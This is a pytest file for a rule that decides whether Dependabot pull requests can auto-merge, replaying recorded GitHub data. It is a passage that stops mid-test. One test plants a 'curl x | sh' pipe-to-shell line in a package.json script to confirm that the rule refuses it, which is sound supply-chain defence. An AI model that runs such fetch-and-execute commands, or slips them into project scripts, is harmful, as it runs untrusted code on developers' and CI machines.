"""The safe-PR rule's Dependabot path (spec: auto-merge, the Dependabot requirements;
dependabot-auto-merge design D1-D9).

The pull-request tests start from real pull requests as GitHub and git answered for them on
2026-12-01 (fixtures/auto_merge, provenance.json): troupe#579 (a patch, a package's manifest),
infrastructure#440 (a patch, the root pyproject.toml), website#168 (a 0.y minor, the root
package.json), website#55 (a major), infrastructure#432 (an Actions update) and troupe#541 (a
release-please pull request). Each test changes the one answer its scenario is about. A read the
fixture doesn't hold fails the test.
"""

import base64
import copy
import json
import re
from pathlib import Path
from typing import Any

import pytest
from hypothesis import given
from hypothesis import strategies as st

import auto_merge as am
import auto_merge_dependabot as dep
import auto_merge_queue as amq
import dependabot_issues

pytestmark = pytest.mark.auto_merge

FIXTURES = Path(__file__).parent / "fixtures" / "auto_merge"
CONFIG = am.read_config(Path(__file__).resolve().parents[2])


# --- Helpers over a recorded pull request ---------------------------------------------------------


class Recorded:
    """One recorded pull request's tape, to change and judge."""

    def __init__(self, name: str) -> None:
        self.repository, number = name.rsplit("-", 1)
        self.number = int(number)
        self.tape: dict[str, Any] = copy.deepcopy(_load(name))

    def _key(self, prefix: str, middle: str) -> str:
        found = [k for k in self.tape if k.startswith(prefix) and middle in k]
        assert len(found) == 1, (prefix, middle, found)
        return found[0]

    @property
    def pull(self) -> dict[str, Any]:
        key = self._key("GRAPHQL", f'"number": {self.number}')
        result: dict[str, Any] = self.tape[key]["repository"]["pullRequest"]
        return result

    @property
    def head(self) -> str:
        return str(self.pull["headRefOid"])

    @property
    def base(self) -> str:
        return str(self.tape[f"GIT merge-base {self.repository} {self.number} {self.head}"])

    @property
    def commits(self) -> list[dict[str, Any]]:
        result: list[dict[str, Any]] = self.tape[self._key("GET", f"/pulls/{self.number}/commits")]
        return result

    @property
    def runs(self) -> list[dict[str, Any]]:
        key = self._key("GET", f"/actions/runs?head_sha={self.head}")
        result: list[dict[str, Any]] = self.tape[key]["workflow_runs"]
        return result

    def file(self, revision: str, path: str) -> str:
        answer = self.tape[f"GIT show {self.repository} {revision} {path}"]
        return base64.b64decode(answer["__base64__"]).decode()

    def set_file(self, revision: str, path: str, text: str) -> None:
        self.tape[f"GIT show {self.repository} {revision} {path}"] = {
            "__base64__": base64.b64encode(text.encode()).decode()
        }

    def green(self) -> Recorded:
        """Every required check passed on the head, as it would once CI is green."""
        runs = self.tape[self._key("GET", f"/commits/{self.head}/check-runs")]["check_runs"]
        for run in runs:
            run.update(status="completed", conclusion="success")
        status = self.tape[self._key("GET", f"/commits/{self.head}/status")]
        for item in status["statuses"]:
            item["state"] = "success"
        return self

    def pr(self) -> am.PullRequest:
        return am.PullRequest(
            am.Replay(self.tape),
            self.repository,
            self.number,
            CONFIG.repositories[self.repository],
            lambda _: (0, 0),
            am.ReplayGit(self.tape),
        )

    def judged(self) -> am.Verdict:
        return am.judge(self.pr())

    def check(self, name: str) -> am.Check:
        found = [c for c in am.judge_every(self.pr()).checks if c.name == name]
        assert len(found) == 1, name
        return found[0]


_LOADED: dict[str, dict[str, Any]] = {}


def _load(name: str) -> dict[str, Any]:
    if name not in _LOADED:
        _LOADED[name] = json.loads((FIXTURES / f"{name}.json").read_text(encoding="utf-8"))
    return _LOADED[name]


def qualifies(recorded: Recorded) -> None:
    verdict = recorded.judged()
    assert verdict.error is None, verdict.error
    assert verdict.qualified, verdict.line()


def refused(recorded: Recorded, name: str, saw: str) -> None:
    verdict = recorded.judged()
    assert verdict.error is None, verdict.error
    assert not verdict.qualified
    assert verdict.checks[-1].name == name, verdict.line()
    assert re.search(saw, verdict.checks[-1].saw), verdict.checks[-1].saw


# --- The path is chosen from the account (D1) -----------------------------------------------------


def test_a_dependabot_patch_update_of_a_packages_manifest_qualifies_with_no_review() -> None:
    recorded = Recorded("troupe-579")
    verdict = recorded.judged()
    assert verdict.qualified, verdict.line()
    assert recorded.pr().dependabot
    names = [check.name for check in verdict.checks]
    assert names == [
        "ready",
        "queued once per head",
        "required checks",
        "conversations",
        "Dependabot's commits",
        "started by Dependabot",
        "archived",
        "closed issues",
        "dependency versions only",
        "the update",
        "protected",
        "size",
    ]
    assert "review" not in names


def test_it_qualifies_reading_no_review_run_or_result() -> None:
    """The fixture holds no review read, and a read it doesn't hold fails, so qualifying proves
    none was made (owner, 2026-12-01: the diff check replaces the review on this path)."""
    recorded = Recorded("troupe-579")
    assert not [k for k in recorded.tape if "claude-review.yml" in k or k.startswith("RAW ")]
    qualifies(recorded)


@pytest.mark.parametrize(
    "author",
    [
        {"__typename": "User", "login": "dependabot"},
        {"__typename": "Bot", "login": "dependabot", "databaseId": 1},
        {"__typename": "Bot", "login": "dependabot"},
        {"login": "dependabot"},
    ],
)
def test_only_dependabots_account_id_takes_the_path(author: dict[str, object]) -> None:
    recorded = Recorded("troupe-579")
    recorded.pull["author"] = author
    assert not recorded.pr().dependabot


def test_a_persons_look_alike_is_judged_as_a_persons_pull_request() -> None:
    recorded = Recorded("infrastructure-440")
    recorded.pull["author"] = {"__typename": "User", "login": "martin-at-hpsgd"}
    assert recorded.pull["title"].startswith("chore(deps-dev): Bump coverage")
    refused(recorded, "commits", r"author is a bot \(dependabot\[bot\]\)")


def test_a_release_please_pull_request_stays_on_the_usual_path_and_is_refused() -> None:
    recorded = Recorded("troupe-541")
    recorded.pull.update(state="OPEN", mergeable="MERGEABLE", mergeQueueEntry=None)
    assert not recorded.pr().dependabot
    refused(recorded, "commits", r"troupe-run-release\[bot\]")


# --- Dependabot's commits (D2) --------------------------------------------------------------------


def test_a_persons_commit_on_dependabots_branch_is_refused() -> None:
    recorded = Recorded("troupe-579")
    extra = copy.deepcopy(recorded.commits[0])
    extra["sha"] = "f" * 40
    extra["author"] = {"login": "martin-at-hpsgd", "id": 7, "type": "User"}
    recorded.commits.append(extra)
    refused(recorded, "Dependabot's commits", r"ffffff.'s author is martin-at-hpsgd")


def test_an_unverified_commit_is_refused() -> None:
    recorded = Recorded("troupe-579")
    recorded.commits[0]["commit"]["verification"]["verified"] = False
    refused(recorded, "Dependabot's commits", "isn't verified as signed by GitHub")


def test_a_commit_not_committed_by_github_is_refused() -> None:
    recorded = Recorded("troupe-579")
    recorded.commits[0]["committer"] = {"login": "dependabot[bot]", "id": dep.DEPENDABOT_ID}
    refused(recorded, "Dependabot's commits", r"committer is dependabot\[bot\], not GitHub")


def without_sign_off(recorded: Recorded) -> Recorded:
    for item in recorded.commits:
        message = item["commit"]["message"]
        assert "Signed-off-by:" in message
        item["commit"]["message"] = message.replace("Signed-off-by:", "Signed:")
    return recorded


@pytest.mark.parametrize("name", ["troupe-579", "infrastructure-440"])
def test_a_commit_without_sign_off_is_refused_where_dco_is_required(name: str) -> None:
    """troupe's and infrastructure's main rules, as recorded, require DCO."""
    refused(without_sign_off(Recorded(name)), "Dependabot's commits", "has no Signed-off-by")


def test_a_website_commit_without_sign_off_passes_dependabots_commits() -> None:
    """website's main rules don't require DCO (owner, 2026-12-05, #481)."""
    check = without_sign_off(Recorded("website-168").green()).check("Dependabot's commits")
    assert check.ok, check.saw
    assert check.saw == (
        "1 commit(s), each Dependabot's and signed by GitHub; website requires no sign-off"
    )


def test_a_website_dependabot_update_without_sign_off_qualifies_once_green() -> None:
    qualifies(without_sign_off(Recorded("website-168").green()))


def test_a_commit_whose_author_cant_be_read_is_refused() -> None:
    recorded = Recorded("troupe-579")
    recorded.commits[0]["author"] = None
    refused(recorded, "Dependabot's commits", "author is unreadable")


# --- Started by Dependabot (D3) -------------------------------------------------------------------


def test_runs_started_by_dependabot_and_the_issue_linking_app_hold() -> None:
    recorded = Recorded("troupe-579")
    logins = {r[role]["login"] for r in recorded.runs for role in ("actor", "triggering_actor")}
    assert logins == {"dependabot[bot]", "troupe-run-dependabot[bot]"}
    assert recorded.check("started by Dependabot").ok


def test_a_run_the_owner_started_is_refused() -> None:
    recorded = Recorded("troupe-579")
    recorded.runs[0]["triggering_actor"] = {"login": "martin-at-hpsgd"}
    refused(recorded, "started by Dependabot", "martin-at-hpsgd")


def test_no_run_for_the_head_is_refused() -> None:
    recorded = Recorded("troupe-579")
    recorded.runs.clear()
    refused(recorded, "started by Dependabot", "can't be read")


# --- The update (D4) ------------------------------------------------------------------------------


def test_a_0y_minor_update_counts_as_minor_and_qualifies_once_green() -> None:
    recorded = Recorded("website-168").green()
    assert "0.42.11 to 0.43.1 (minor)" in recorded.check("the update").saw
    qualifies(recorded)


def test_website_168_is_refused_today_only_for_its_failing_check() -> None:
    refused(Recorded("website-168"), "required checks", "test failure")


def test_a_major_update_is_refused_naming_it() -> None:
    recorded = Recorded("website-55").green()
    refused(recorded, "the update", r"typescript 6\.0\.3 to 7\.0\.2 is a major update")


def test_metadata_disagreeing_with_the_versions_is_refused() -> None:
    recorded = Recorded("troupe-579")
    message = recorded.commits[0]["commit"]["message"]
    recorded.commits[0]["commit"]["message"] = message.replace("semver-patch", "semver-minor")
    refused(recorded, "the update", "is patch, Dependabot says minor")


def test_a_lockfile_version_other_than_dependabots_is_refused() -> None:
    recorded = Recorded("troupe-579")
    message = recorded.commits[0]["commit"]["message"]
    recorded.commits[0]["commit"]["message"] = message.replace(
        "dependency-version: 2.14.4", "dependency-version: 2.14.5"
    )
    refused(recorded, "the update", "the lockfile says 2.14.4, Dependabot says 2.14.5")


def test_no_metadata_is_refused_as_unreadable() -> None:
    recorded = Recorded("troupe-579")
    message = recorded.commits[0]["commit"]["message"]
    recorded.commits[0]["commit"]["message"] = message.replace("updated-dependencies:", "x:")
    refused(
        recorded,
        "dependency versions only",
        "can't be read: the commit has no updated-dependencies",
    )


def test_a_version_that_cant_be_compared_is_refused() -> None:
    recorded = Recorded("troupe-579")
    text = recorded.file(recorded.head, "uv.lock")
    recorded.set_file(recorded.head, "uv.lock", text.replace('"2.14.4"', '"2.14.4rc1"'))
    refused(recorded, "the update", "can't be compared")


def test_two_lockfile_entries_of_one_name_are_refused() -> None:
    recorded = Recorded("troupe-579")
    text = recorded.file(recorded.head, "uv.lock")
    recorded.set_file(
        recorded.head, "uv.lock", text + '\n[[package]]\nname = "pydantic"\nversion = "1.10.0"\n'
    )
    refused(recorded, "the update", "lists pydantic 2 times")


def test_an_actions_update_has_no_lockfile_versions_and_changes_workflows() -> None:
    recorded = Recorded("infrastructure-432").green()
    refused(
        recorded, "dependency versions only", r"\.github/workflows/ci\.yml is neither a manifest"
    )
    assert "astral-sh/setup-uv's versions can't be read" in recorded.check("the update").saw
    assert not recorded.check("protected").ok


def test_with_no_update_types_listed_nothing_qualifies() -> None:
    recorded = Recorded("troupe-579")
    rules = CONFIG.repositories["troupe"]
    off = dep.DependabotRules((), rules.dependabot.manifests, rules.dependabot.lockfiles,
                              rules.dependabot.pushers)  # fmt: skip
    pr = recorded.pr()
    pr.rules = am.Rules(**{**rules.__dict__, "dependabot": off})
    verdict = am.judge(pr)
    assert not verdict.qualified
    assert verdict.checks[-1].saw == "pydantic 2.14.3 to 2.14.4 is a patch update"


@pytest.mark.parametrize(
    ("old", "new", "kind"),
    [
        ("2.14.3", "2.14.4", "patch"),
        ("3.52.0", "3.57.0", "minor"),
        ("6.0.3", "7.0.2", "major"),
        ("0.42.11", "0.43.1", "minor"),
        ("0.17.5", "0.17.6", "patch"),
        ("0.9.3", "1.0.0", "major"),
        ("2.16", "2.17", "minor"),
        ("6.0.12.20261113", "6.0.12.20261122", "patch"),
        ("7.17", "7.17.1", "patch"),
    ],
)
def test_update_kind_reads_the_first_number_that_differs(old: str, new: str, kind: str) -> None:
    assert dep.update_kind(old, new) == kind


@pytest.mark.parametrize(("old", "new"), [("1.0.0", "1.0.0"), ("2.0", "1.9"), ("1.0", "v1.1")])
def test_update_kind_refuses_what_isnt_a_numeric_upgrade(old: str, new: str) -> None:
    with pytest.raises(dep.UnreadableError):
        dep.update_kind(old, new)


def test_metadata_with_several_dependencies_and_quoted_names_is_read() -> None:
    message = (
        "chore(deps): Bump the web group\n\n---\nupdated-dependencies:\n"
        '- dependency-name: "@astrojs/starlight"\n  dependency-version: 0.43.1\n'
        "  dependency-type: direct:production\n  update-type: version-update:semver-minor\n"
        "- dependency-name: astro\n  dependency-version: 7.4.14\n"
        "  dependency-type: direct:production\n  update-type: version-update:semver-patch\n"
        "...\n\nSigned-off-by: dependabot[bot] <support@github.com>"
    )
    assert dep.updates_in(message) == [
        dep.Update("@astrojs/starlight", "0.43.1", "minor"),
        dep.Update("astro", "7.4.14", "patch"),
    ]


@pytest.mark.parametrize(
    ("block", "said"),
    [
        ("updated-dependencies:\n- dependency-name: x\n"
         "  update-type: version-update:semver-patch\n...", "no dependency-version"),
        ("updated-dependencies:\n- dependency-name: x\n  dependency-version: 1\n"
         "  update-type: security\n...", "isn't a semver update type"),
        ("updated-dependencies:\n...", "names no dependency"),
        ("updated-dependencies:\n- dependency-name: x\n  dependency-version: 1\n", "doesn't end"),
        ("updated-dependencies:\nstray\n...", "can't read"),
    ],
)  # fmt: skip
def test_malformed_metadata_is_unreadable(block: str, said: str) -> None:
    with pytest.raises(dep.UnreadableError, match=said):
        dep.updates_in("subject\n\n" + block)


def test_commits_disagreeing_about_a_dependency_are_unreadable() -> None:
    one = "updated-dependencies:\n- dependency-name: x\n  dependency-version: {v}\n"
    one += "  update-type: version-update:semver-patch\n..."
    with pytest.raises(dep.UnreadableError, match="disagree about x"):
        dep.updates_of([one.format(v="1.0.1"), one.format(v="1.0.2")])


# --- Dependency versions only (D5) and protected (D7) ---------------------------------------------


def test_dependabots_version_change_to_the_root_pyproject_isnt_protected() -> None:
    recorded = Recorded("infrastructure-440")
    assert CONFIG.repositories["infrastructure"].is_protected("pyproject.toml")
    assert recorded.check("dependency versions only").ok
    assert recorded.check("protected").saw == (
        "none of its 2 files is protected (pyproject.toml changing only dependency versions)"
    )
    qualifies(recorded)


def test_dependabots_version_change_to_the_root_package_json_isnt_protected() -> None:
    recorded = Recorded("website-168").green()
    assert recorded.check("protected").ok


def test_a_tool_setting_changed_too_is_refused_and_the_manifest_stays_protected() -> None:
    recorded = Recorded("infrastructure-440")
    text = recorded.file(recorded.head, "pyproject.toml")
    recorded.set_file(
        recorded.head, "pyproject.toml", text.replace("line-length = 100", "line-length = 120")
    )
    refused(recorded, "dependency versions only", "more than its dependency lists changed")
    assert not recorded.check("protected").ok


def test_a_dependency_added_is_refused() -> None:
    recorded = Recorded("infrastructure-440")
    text = recorded.file(recorded.head, "pyproject.toml")
    recorded.set_file(
        recorded.head,
        "pyproject.toml",
        text.replace('"pip-audit>=2.10.1",', '"pip-audit>=2.10.1",\n    "requests>=2",'),
    )
    refused(recorded, "dependency versions only", "gained or lost a dependency")


def test_another_dependencys_version_changed_is_refused() -> None:
    recorded = Recorded("infrastructure-440")
    text = recorded.file(recorded.head, "pyproject.toml")
    recorded.set_file(recorded.head, "pyproject.toml", text.replace("ruff>=0.17.6", "ruff>=0.18"))
    refused(recorded, "dependency versions only", "ruff's version changed, but Dependabot")


def test_a_git_source_instead_of_a_version_is_refused() -> None:
    recorded = Recorded("website-168").green()
    text = recorded.file(recorded.head, "package.json")
    recorded.set_file(
        recorded.head,
        "package.json",
        text.replace('"@astrojs/starlight": "0.43.1"', '"@astrojs/starlight": "github:x/y"'),
    )
    refused(recorded, "dependency versions only", "isn't a version range")


def test_a_package_json_script_changed_too_is_refused() -> None:
    recorded = Recorded("website-168").green()
    text = recorded.file(recorded.head, "package.json")
    recorded.set_file(recorded.head, "package.json", text.replace("astro dev", "curl x | sh"))
    refused(recorded, "dependency versions only", "more than its dependencies changed")


def test_a_manifest_that_isnt_modified_is_refused() -> None:
    recorded = Recorded("troupe-579")
    files = recorded.tape[recorded._key("GET", "/pulls/579/files")]
    manifest = next(f for f in files if f["filename"].endswith("pyproject.toml"))
    manifest["status"] = "added"
    refused(recorded, "dependency versions only", "it's added, not modified")


@pytest.mark.parametrize("path", ["scripts/tool/pyproject.toml", ".github/x/pyproject.toml"])
def test_a_version_only_manifest_under_another_protected_entry_stays_protected(path: str) -> None:
    """Only the root-manifest entries are lifted: `scripts/**` and `.github/**` still protect."""
    recorded = Recorded("infrastructure-440")
    files = recorded.tape[recorded._key("GET", "/pulls/440/files")]
    manifest = next(f for f in files if f["filename"] == "pyproject.toml")
    manifest["filename"] = path
    for revision in (recorded.base, recorded.head):
        recorded.set_file(revision, path, recorded.file(revision, "pyproject.toml"))
    assert recorded.check("dependency versions only").ok
    refused(recorded, "protected", re.escape(f"changes {path}"))


def test_a_person_changing_only_a_version_in_the_root_manifest_is_protected() -> None:
    recorded = Recorded("infrastructure-440")
    recorded.pull["author"] = {"__typename": "User", "login": "martin-at-hpsgd"}
    assert recorded.check("protected").saw == "changes pyproject.toml"


def _pyproject(dependencies: list[str], extra: str = "") -> bytes:
    listed = ", ".join(json.dumps(d) for d in dependencies)
    return f'[project]\nname = "x"\ndependencies = [{listed}]\n{extra}'.encode()


@pytest.mark.parametrize(
    ("before", "after", "said"),
    [
        (["a>=1"], ["a @ https://x/a.whl"], "isn't a name and a version specifier"),
        (["a>=1"], ["a[x]>=2"], "more than its version changed"),
        (["a>=1; python_version<'3.13'"], ["a>=2"], "more than its version changed"),
        (["a>=1"], ["b>=1"], "more than its version changed"),
        (["a>=1"], ["a>=1", "b"], "gained or lost"),
    ],
)
def test_a_pyproject_change_beyond_a_version_is_refused(
    before: list[str], after: list[str], said: str
) -> None:
    with pytest.raises(dep.UnreadableError, match=re.escape(said)):
        dep.versions_only("pyproject.toml", _pyproject(before), _pyproject(after), ["a"])


def test_names_compare_as_pep_503_and_optional_and_group_lists_count() -> None:
    before = _pyproject(
        ["Types_PyYAML>=6.0"], '[project.optional-dependencies]\nx = ["b>=1"]\n'
        '[dependency-groups]\ndev = ["c>=1", {include-group = "x"}]\n'
    )  # fmt: skip
    after = _pyproject(
        ["Types_PyYAML>=6.1"], '[project.optional-dependencies]\nx = ["b>=2"]\n'
        '[dependency-groups]\ndev = ["c>=3", {include-group = "x"}]\n'
    )  # fmt: skip
    dep.versions_only("pyproject.toml", before, after, ["types-pyyaml", "b", "c"])
    with pytest.raises(dep.UnreadableError, match="c's version changed"):
        dep.versions_only("pyproject.toml", before, after, ["types-pyyaml", "b"])


def test_a_manifest_the_rule_has_no_parser_for_is_refused() -> None:
    with pytest.raises(dep.UnreadableError, match="no parser"):
        dep.versions_only("setup.cfg", b"", b"", ["a"])


def test_a_package_json_dependency_removed_is_refused() -> None:
    before = json.dumps({"dependencies": {"a": "^1.0.0", "b": "1.0.0"}}).encode()
    after = json.dumps({"dependencies": {"a": "^1.1.0"}}).encode()
    with pytest.raises(dep.UnreadableError, match="gained or lost"):
        dep.versions_only("package.json", before, after, ["a"])


@pytest.mark.parametrize("value", ["npm:other@1.0.0", "file:../a", "https://x/a.tgz", "x/y#main"])
def test_a_package_json_source_isnt_a_version_range(value: str) -> None:
    before = json.dumps({"devDependencies": {"a": "^1.0.0"}}).encode()
    after = json.dumps({"devDependencies": {"a": value}}).encode()
    with pytest.raises(dep.UnreadableError, match="isn't a version range"):
        dep.versions_only("package.json", before, after, ["a"])


# A direct model of D5 for dependency lists: entries pair up by position, and a pair differs only
# in the specifier of a named dependency, the new specifier being made of specifier characters.
_NAMES = st.sampled_from(["a", "b", "c"])
_SPECS = st.sampled_from(["", ">=1", ">=1.2", "==2.0.1", "~=3.1", ">=1,<2", "@ https://x"])


@given(
    before=st.lists(st.tuples(_NAMES, _SPECS), max_size=4),
    after=st.lists(st.tuples(_NAMES, _SPECS), max_size=4),
    named=st.sets(_NAMES),
)
def test_the_pyproject_check_agrees_with_a_model_of_the_rule(
    before: list[tuple[str, str]], after: list[tuple[str, str]], named: set[str]
) -> None:
    def text(entries: list[tuple[str, str]]) -> bytes:
        return _pyproject([f"{name}{spec}" for name, spec in entries])

    def model() -> bool:
        if len(before) != len(after):
            return False
        for (old_name, old_spec), (new_name, new_spec) in zip(before, after, strict=True):
            if (old_name, old_spec) == (new_name, new_spec):
                continue
            if old_name != new_name or new_name not in named or "@" in new_spec + old_spec:
                return False
        return True

    try:
        dep.versions_only("pyproject.toml", text(before), text(after), named)
    except dep.UnreadableError:
        assert not model()
    else:
        assert model()


# --- No update-type (dependabot-update-type D1-D4) -----------------------------------------------
# troupe#619 (uv-build's requirement range, manifests only) and website#185 (fast-xml-parser, an
# indirect dependency, package-lock.json only), recorded 2026-12-03: Dependabot gave neither an
# update-type, and auto-merge run 47097649869 refused both as unreadable.

_UV_BUILD = "packages/troupe/pyproject.toml"


def _edit_message(recorded: Recorded, old: str, new: str) -> None:
    message = recorded.commits[0]["commit"]["message"]
    assert old in message
    recorded.commits[0]["commit"]["message"] = message.replace(old, new)


def test_their_real_metadata_reads_as_no_update_type() -> None:
    for name, update in (
        ("troupe-619", dep.Update("uv-build", "0.13.10", None)),
        ("website-185", dep.Update("fast-xml-parser", "5.12.1", None)),
    ):
        recorded = Recorded(name)
        assert dep.updates_of(c["commit"]["message"] for c in recorded.commits) == [update]


def test_a_requirement_range_patch_with_no_update_type_qualifies() -> None:
    recorded = Recorded("troupe-619")
    assert recorded.check("the update").saw == (
        "uv-build '>=0.13.8,<0.14' to '>=0.13.10,<0.14' (patch, no update-type) "
        "(allowed: minor, patch)"
    )
    assert recorded.check("dependency versions only").saw.startswith(
        "15 manifest(s) changed only in the versions of uv-build 0.13.10 (no update-type)"
    )
    qualifies(recorded)


def test_an_indirect_patch_with_no_update_type_qualifies() -> None:
    recorded = Recorded("website-185")
    assert recorded.check("the update").saw == (
        "fast-xml-parser 5.12.0 to 5.12.1 (patch, no update-type) (allowed: minor, patch)"
    )
    qualifies(recorded)


def test_with_no_update_type_the_lockfile_and_the_manifest_both_count() -> None:
    recorded = Recorded("website-168").green()
    _edit_message(recorded, "  update-type: version-update:semver-minor\n", "")
    assert recorded.check("the update").saw.startswith(
        "@astrojs/starlight '0.42.11' to '0.43.1', 0.42.11 to 0.43.1 (minor, no update-type)"
    )
    qualifies(recorded)
    text = recorded.file(recorded.head, "package.json")
    recorded.set_file(recorded.head, "package.json", text.replace('"0.43.1"', '"1.0.0"'))
    refused(recorded, "the update", r"'0\.42\.11' to '1\.0\.0'.* is a major update")


def test_a_range_widened_to_a_new_major_is_refused() -> None:
    recorded = Recorded("troupe-619")
    text = recorded.file(recorded.head, _UV_BUILD)
    recorded.set_file(recorded.head, _UV_BUILD, text.replace(">=0.13.10,<0.14", ">=0.13.10,<1.0"))
    refused(
        recorded, "the update", r"'>=0\.13\.8,<0\.14' to '>=0\.13\.10,<1\.0'.* is a major update"
    )


def test_an_indirect_major_is_refused() -> None:
    recorded = Recorded("website-185")
    text = recorded.file(recorded.head, "package-lock.json")
    recorded.set_file(recorded.head, "package-lock.json", text.replace('"5.12.1"', '"6.0.0"'))
    _edit_message(recorded, "dependency-version: 5.12.1", "dependency-version: 6.0.0")
    refused(recorded, "the update", r"fast-xml-parser 5\.12\.0 to 6\.0\.0 is a major update")


def test_with_no_update_type_a_lockfile_version_other_than_dependabots_is_refused() -> None:
    recorded = Recorded("website-185")  # as troupe#620: the lockfile 3.60.0, Dependabot 3.59.0
    _edit_message(recorded, "dependency-version: 5.12.1", "dependency-version: 5.12.2")
    refused(recorded, "the update", "the lockfile says 5.12.1, Dependabot says 5.12.2")


def test_with_no_update_type_a_requirement_without_dependabots_version_is_refused() -> None:
    recorded = Recorded("troupe-619")
    _edit_message(recorded, "dependency-version: 0.13.10", "dependency-version: 0.13.11")
    refused(
        recorded, "the update", "the requirement says '>=0.13.10,<0.14', Dependabot says 0.13.11"
    )


def test_with_no_update_type_and_no_version_moved_it_is_unreadable() -> None:
    recorded = Recorded("website-185")
    recorded.set_file(
        recorded.head, "package-lock.json", recorded.file(recorded.base, "package-lock.json")
    )
    refused(recorded, "the update", "no changed lockfile or manifest moves its version")


def test_an_update_type_that_isnt_one_is_still_unreadable() -> None:
    recorded = Recorded("website-185")
    _edit_message(
        recorded,
        "  dependency-type: indirect\n",
        "  dependency-type: indirect\n  update-type: security\n",
    )
    refused(
        recorded, "dependency versions only", "update-type 'security' isn't a semver update type"
    )


def test_a_build_backend_changed_too_is_refused() -> None:
    recorded = Recorded("troupe-619")
    text = recorded.file(recorded.head, _UV_BUILD)
    recorded.set_file(
        recorded.head,
        _UV_BUILD,
        text.replace('build-backend = "uv_build"', 'build-backend = "hatchling.build"'),
    )
    refused(recorded, "dependency versions only", f"{_UV_BUILD}: more than its dependency lists")


def test_build_requirements_are_a_dependency_list() -> None:
    def text(requires: str) -> bytes:
        return f'[project]\nname = "x"\n\n[build-system]\nrequires = [{requires}]\n'.encode()

    moves = dep.versions_only("pyproject.toml", text('"uv_build>=0.13.8,<0.14"'),
                              text('"uv_build>=0.13.10,<0.14"'), ["uv-build"])  # fmt: skip
    assert moves == [dep.Move("uv-build", ">=0.13.8,<0.14", ">=0.13.10,<0.14", python=True)]
    with pytest.raises(dep.UnreadableError, match="uv-build's version changed, but Dependabot"):
        dep.versions_only("pyproject.toml", text('"uv_build>=1"'), text('"uv_build>=2"'), ["x"])


@pytest.mark.parametrize(
    ("old", "new", "kind"),
    [
        (">=0.13.8,<0.14", ">=0.13.10,<0.14", "patch"),
        ("<0.14,>=0.13.8", ">=0.13.10,<0.14", "patch"),
        (">=1.2,<2", ">=1.2,<3", "major"),
        ("^5.12.0", "^5.13.0", "minor"),
        ("0.42.11", "0.43.1", "minor"),
        (">=1.2 <2", ">=1.2 <2", None),
        ("", "", None),
    ],
)
def test_specifier_kind_pairs_the_bounds_by_operator(old: str, new: str, kind: str | None) -> None:
    assert dep.specifier_kind(old, new) == kind


@pytest.mark.parametrize(
    ("old", "new", "said"),
    [
        (">=1,<2", ">=1", "don't have the same operators"),
        ("^1.0.0 || ^2.0.0", "^2.0.0", "choice of ranges"),
        (">=1,>=2", ">=1,>=3", "two >= bounds"),
        (">=2", ">=1", "isn't an upgrade"),
        ("1.x", "2.x", "can't be compared"),
    ],
)
def test_specifier_kind_refuses_what_it_cant_count(old: str, new: str, said: str) -> None:
    with pytest.raises(dep.UnreadableError, match=re.escape(said)):
        dep.specifier_kind(old, new)


_BOUNDS = st.lists(
    st.tuples(st.sampled_from(["", ">=", "<", "^", "~=", "=="]),
              st.lists(st.integers(0, 3), min_size=1, max_size=3)),
    min_size=1, max_size=3,
)  # fmt: skip


@given(old=_BOUNDS, new=_BOUNDS, separator=st.sampled_from([",", " ", ", "]))
def test_specifier_kind_agrees_with_dependabot_issues_range_kind(
    old: list[tuple[str, list[int]]], new: list[tuple[str, list[int]]], separator: str
) -> None:
    def spec(bounds: list[tuple[str, list[int]]]) -> str:
        return separator.join(op + ".".join(map(str, parts)) for op, parts in bounds)

    try:
        kind = dep.specifier_kind(spec(old), spec(new))
    except dep.UnreadableError:
        return
    if kind is not None:
        assert dependabot_issues.range_kind(spec(old), spec(new)) == kind


# --- The lockfiles --------------------------------------------------------------------------------


def test_lockfile_versions_are_read_from_uv_lock_and_package_lock() -> None:
    uv = b'version = 1\n\n[[package]]\nname = "Types-PyYAML"\nversion = "6.0.12"\n'
    assert dep.lockfile_version("uv.lock", uv, "types_pyyaml") == "6.0.12"
    assert dep.lockfile_version("uv.lock", uv, "other") is None
    assert dep.lockfile_version("uv.lock", None, "other") is None
    npm = json.dumps({"packages": {"node_modules/@a/b": {"version": "1.2.3"}}}).encode()
    assert dep.lockfile_version("package-lock.json", npm, "@a/b") == "1.2.3"
    with pytest.raises(dep.UnreadableError, match="isn't a lockfile"):
        dep.lockfile_version("Cargo.lock", b"", "a")
    with pytest.raises(dep.UnreadableError, match="can't be parsed"):
        dep.lockfile_version("uv.lock", b"[[", "a")


# --- The record (D9) ------------------------------------------------------------------------------


def test_the_comment_names_the_dependabot_path() -> None:
    recorded = Recorded("troupe-579")
    pr = recorded.pr()
    verdict = am.judge(pr)
    body = amq.comment_body(pr, verdict, "queued")
    assert f"under the {amq.RULE}, on the Dependabot path." in body
    assert "| the update | pydantic 2.14.3 to 2.14.4 (patch)" in body


def test_a_persons_comment_doesnt_name_the_path() -> None:
    recorded = Recorded("infrastructure-440")
    recorded.pull["author"] = {"__typename": "User", "login": "martin-at-hpsgd"}
    body = amq.comment_body(recorded.pr(), am.Verdict(True), "dry-run")
    assert "Dependabot path" not in body


# --- The git data (D6) ----------------------------------------------------------------------------


def _git(where: Path, *args: str) -> str:
    import subprocess

    done = subprocess.run(
        ["git", "-C", str(where), "-c", "user.name=t", "-c", "user.email=t@example.com",
         "-c", "init.defaultBranch=main", *args],
        capture_output=True, text=True, check=True,
    )  # fmt: skip
    return done.stdout.strip()


def test_clones_read_the_merge_base_and_files_and_a_tape_keeps_them(tmp_path: Path) -> None:
    """A clone of a local origin stands in for GitHub's: main, and a pull request's head ref."""
    origin = tmp_path / "origin"
    origin.mkdir()
    _git(origin, "init", "-q")
    (origin / "package.json").write_text('{"a": 1}\n', encoding="utf-8")
    _git(origin, "add", "-A")
    _git(origin, "commit", "-q", "-m", "base")
    base = _git(origin, "rev-parse", "HEAD")
    _git(origin, "checkout", "-q", "-b", "bump")
    (origin / "package.json").write_text('{"a": 2}\n', encoding="utf-8")
    _git(origin, "commit", "-q", "-am", "bump")
    head = _git(origin, "rev-parse", "HEAD")
    _git(origin, "update-ref", "refs/pull/5/head", head)
    _git(origin, "checkout", "-q", "main")
    clones = am.Clones(tmp_path / "clones", "lizard")
    (tmp_path / "clones").mkdir()
    _git(tmp_path, "clone", "-q", "--bare", str(origin), str(tmp_path / "clones" / "website.git"))

    tape = am.GitTape(clones)
    assert tape.merge_base("website", 5, head) == base
    assert tape.show("website", head, "package.json") == b'{"a": 2}\n'
    assert tape.show("website", base, "package.json") == b'{"a": 1}\n'
    assert tape.show("website", head, "uv.lock") is None
    with pytest.raises(am.AutoMergeError, match="cat-file"):
